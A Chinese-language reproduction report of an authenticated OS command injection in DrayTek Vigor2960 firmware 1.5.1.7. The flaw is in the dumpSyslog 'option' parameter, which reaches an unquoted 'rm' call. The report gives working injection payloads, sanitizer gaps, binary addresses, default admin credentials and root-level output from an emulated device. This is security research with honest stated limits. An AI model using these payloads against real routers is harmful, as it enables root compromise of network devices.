# VULN-dumpsyslog-rm-cmdinj —— DrayTek Vigor2960 1.5.1.7 认证后 `action=dumpSyslog` 的 `option` 参数在未加引号的 `rm %s` 里 OS 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=dumpSyslog` 处理（handler vaddr 0x23064）。`option` 过清洗函数 0xac80（把 `; % \` | > ' " $ TAB LF CR` 换成 `+`，**保留单个 `&`、空格与 `/`**），拼路径 `/tmp/<option>`（0x230e0，32 字节缓冲），先 `system("/sbin/logread >/tmp/'%s'")`（格式 0x37cec，0x2310c），再 `fopen`、打印下载头，最后经输出 helper 0xd740 执行**未加引号**的 `rm %s`（格式 0x32e6c，`system` 在 0x810）
- 触发机理：`option=w2amp&id` → shell 执行 `rm /tmp/w2amp & id`，`id` 的 stdout 由 CGI 继承、出现在响应正文里（在 CGI 自己的下载头之前）
- 可观察现象（对照 → 触发）：
  - 对照：`option=w2ctl1`（admin 会话）→ HTTP 200，正文 0 字节
  - 触发：`option=w2amp&id` → HTTP 200（122 字节），正文以 `uid=0(root) gid=0(root)` 开头，随后是 `Content-type: text/html` / `Content-Disposition: attachment; filename=w2amp&id` / `Content-Length: 0`
  - 触发 2：`option=w2u&uname` → HTTP 200（105 字节），正文以 `Linux` 开头（`uname` 的输出）
  - 上下文：触发 body 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, …}}`
- 证据（本目录）：
  - `evidence/VULN-dumpsyslog-rm-cmdinj.pcap` —— 78 帧真实 dumpcap 抓包（sha256 `f9d7b7cee9815145e92e7010575ef4ea44bc1b1b1ad7a468118521dd76ed1cd5`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-dumpsyslog-rm-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（权限门 0x1e0d4 要求 level > 3；固件出厂默认口令 `admin/admin`，仅本地仿真环境使用）；无会话返回 `status -10`
- `option` 长度受 32 字节路径缓冲限制（`/tmp/<option>` → `option` ≤ 26 字符）；handler 必须先 `fopen(/tmp/<option>)` 成功才走到 `rm` sink —— 而同一条命令里的 `/sbin/logread >/tmp/'<option>'` 重定向会自己创建该文件，所以同一请求里自动满足
- 清洗函数 0xac80 保留单个 `&`、空格与 `/`：`;`、`|`、`>`、引号、`$` 都被换成 `+`（PoC 未单独做 `;` 对照，见 §7）
- 判据是**响应正文里的 `id` / `uname` 输出**（不是 HTTP 200 本身）；这两条命令的输出由 CGI 继承并出现在下载头之前
- **任意文件删除**（`option=<名> /tmp/<目标>` → `rm /tmp/<名> /tmp/<目标>`）这一面**本次未复现成功**：在本仿真里，`/sbin/logread >/tmp/'w2d /tmp/w2del.txt'` 的单引号使重定向目标变成带空格的路径 `/tmp/w2d /tmp/w2del.txt`，父目录 `/tmp/w2d ` 在仿真里 `touch`/重定向都报 `No such file or directory`（见 §7），因此 `fopen` 失败、sink 走不到。命令注入这一面不受影响
- 注入只做了只读命令（`id`、`uname`）；未做删除、写配置、持久化
- 本 handler 不崩溃（无 SIGSEGV），本次未涉及
- 明确规定不覆盖：真机；`option` 之外的其他参数（该 action 只有 `option`）；`dumpSyslog` 的删除面（见上）

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`；本次验证实例容器名 `vigor2960-rv2`、宿主端口 18122，验证完 `docker rm -f`
- 容器内没有 syslogd 缓冲区（`logread: can't find syslogd buffer: No such file or directory`），所以 `/tmp/<option>` 是空文件；不影响注入
- 与真实设备的差异：qemu-user 仿真；无 syslogd 缓冲区

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-dumpsyslog-rm-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-dumpsyslog-rm-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次实际用的是 `--target http://127.0.0.1:18122`、`--capture-port 18122`（抓包 filter `tcp port 18122`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可（本 PoC 不需要 `docker exec`）。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-dumpsyslog-rm-cmdinj.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-dumpsyslog-rm-cmdinj.pcap`，78 帧，11988 字节，sha256 `f9d7b7cee9815145e92e7010575ef4ea44bc1b1b1ad7a468118521dd76ed1cd5`
- 本次运行 nonce：`RV-29f37d65d93119f792532e84`（见 `MANIFEST.json`；`grep -ac` 该串在 PCAP 原始字节中出现 6 次，与 6 个请求的 `X-Repro-Nonce` 头一一对应，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18122`，started_at=`2026-12-22T04:04:18Z`，stopped_at=`2026-12-22T04:04:24Z`，tag=`rv-VULN-dumpsyslog-rm-cmdinj-1797912258-2464852`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-29f37d65d93119f792532e84`
- `MANIFEST.json` verified_at：`2026-12-22T04:04:24Z`
- 复核：`capinfos evidence/VULN-dumpsyslog-rm-cmdinj.pcap`；`grep -a 'RV-29f37d65d93119f792532e84' evidence/VULN-dumpsyslog-rm-cmdinj.pcap`
- 逐流摘要（`tshark -r ... -Y 'http'`，6 个 POST 各占一个 TCP 流，其中 5 个响应落在抓包窗口内，全为 200）：

| 请求帧（流） | 请求（`POST /cgi-bin/mainfunction.cgi`，解码后 body） | 响应帧 | 响应 |
|---|---|---|---|
| 6 (0) | `action=get_validation_code&rtick=…`（46 B） | 12 | 200，text/plain |
| 22 (1) | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=…`（105 B） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR=…;path=/` |
| 36 (2) | `action=dumpSyslog&option=w2ctl1&rtick=…`（51 B，带会话，**对照**） | 38 | 200，0 B |
| 49 (3) | `action=dumpSyslog&option=w2amp%26id&rtick=…`（55 B，**无**会话 Cookie，**上下文**） | 51 | 200，`{"response": {"status": -10, …}}` |
| 59 (4) | `action=dumpSyslog&option=w2amp%26id&rtick=…`（55 B，带会话，**触发**） | 67 | 200，122 B，正文 `uid=0(root) gid=0(root)\nContent-type: text/html\r\nContent-Disposition: attachment; filename=w2amp&id\r\nContent-Length: 0\r\n\r\n` |
| 77 (5) | `action=dumpSyslog&option=w2u%26uname&rtick=…`（56 B，带会话，**触发 2**） | 未落在抓包窗口内 | PoC 侧实测 200，105 B，正文 `Linux\nContent-type: text/html\r\nContent-Disposition: attachment; filename=w2u&uname\r\n…` |

### 5.2 关键响应 / 日志

- 对照（`option=w2ctl1`）：HTTP 200，正文 0 字节 —— 没有命令输出
- 未认证上下文（`option=w2amp&id`，无 Cookie）：HTTP 200，`{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`
- 触发（`option=w2amp&id`，带会话）：HTTP 200，正文

```
uid=0(root) gid=0(root)
Content-type: text/html
Content-Disposition: attachment; filename=w2amp&id
Content-Length: 0

```

  —— `uid=0(root) gid=0(root)` 是 `id` 的输出，handler 自身不会产生；下载头里 `filename=w2amp&id` 印证 `option` 被原样带入
- 触发 2（`option=w2u&uname`，带会话）：HTTP 200，正文以 `Linux` 开头 —— `uname` 的输出
- 容器 lighttpd 日志里对应本次运行的 shell 诊断行（`docker exec vigor2960-rv2 sh -c 'grep -n "cannot remove\|logread" /fw/tmp/log/lighttpd/lighttpd.out'` 的第 196–199 行）：

```
196:logread: can't find syslogd buffer: No such file or directory
197:rm: cannot remove '/tmp/w2amp': No such file or directory
198:logread: can't find syslogd buffer: No such file or directory
199:rm: cannot remove '/tmp/w2u': No such file or directory
```

  —— 证明 `rm /tmp/<option>` 确实被 shell 拆分执行（第 190–195 行是本次 verify 之前 PoC 自测的同类记录）
- 差异只在 `option` 的 `&` 上：只有带 `&` 的请求出现命令输出；对照与未认证上下文没有

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200，body `admin`，带 cookie |
| 对照 | `option=w2ctl1`（带会话） | 200，0 字节，无命令输出 | 200，0 B |
| 上下文 | 触发 body 无会话 Cookie | `status -10` | 200，`status -10` |
| 触发 | `option=w2amp&id`（带会话） | 正文出现 `id` 输出 | 200，`uid=0(root) gid=0(root)` + 下载头 |
| 触发 2 | `option=w2u&uname`（带会话） | 正文出现 `uname` 输出 | 200，正文以 `Linux` 开头 |

## 7. 没测 / 未成功的部分（如实边界）

- **任意文件删除那一面本次没有复现成功**：`option=<名> /tmp/<目标>` 会变成 `rm /tmp/<名> /tmp/<目标>`（两个参数），但前置的 `/sbin/logread >/tmp/'<名> /tmp/<目标>'`（单引号）重定向需要父目录 `/tmp/<名> ` 存在；在本仿真里对该目录（带尾随空格）做 `touch` / 重定向都返回 `No such file or directory`（`chroot /fw sh` 内验证），`fopen` 因此失败、handler 不到 `rm` sink。故删除面记为**未验证**，本次 PASS 只建立在命令注入（`id` / `uname` 回显）上
- 未做 `;` / `|` / 引号等其他分隔符的对照组（清洗函数 0xac80 会把它们换成 `+`，来自 hunt 阶段的静态结论，本次未逐一动态验证）
- 注入只做了只读命令（`id`、`uname`）；未做写文件、改配置、持久化等后续利用
- 容器里没有 syslogd 缓冲区（`logread` 报错），`/tmp/<option>` 是空文件；因此无法验证「导出真实 syslog 内容」这条正常路径的差异
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机
- `evidence/VULN-dumpsyslog-rm-cmdinj.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据；Cookie 值不在本报告中出现）
- hunt 阶段证据（sealed JSON、无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt3/hunt/findings/VULN-dumpsyslog-rm-cmdinj.md`；其中删除测试引用的 `/tmp/v3del.txt` 在本次仿真条件下无法复现（见上）

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler `dumpSyslog` vaddr 0x23064；清洗函数 0xac80；`snprintf(path,0x20,"/tmp/%s")` 0x230e0；`/sbin/logread >/tmp/'%s'` 格式 0x37cec → `system` 0x2310c；输出 helper 0xd740 → `rm %s`（格式 0x32e6c）→ `system` 0x810；权限门 0x1e0d4
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')；CWE-73: External Control of File Name or Path
- 同一固件同类的其他命令注入复现：`REPORT-VULN-settabledetail-pptpif-cmdinj.md`、`REPORT-VULN-swmgroup-cmdinj.md`、`REPORT-VULN-swmprofile-cmdinj.md`
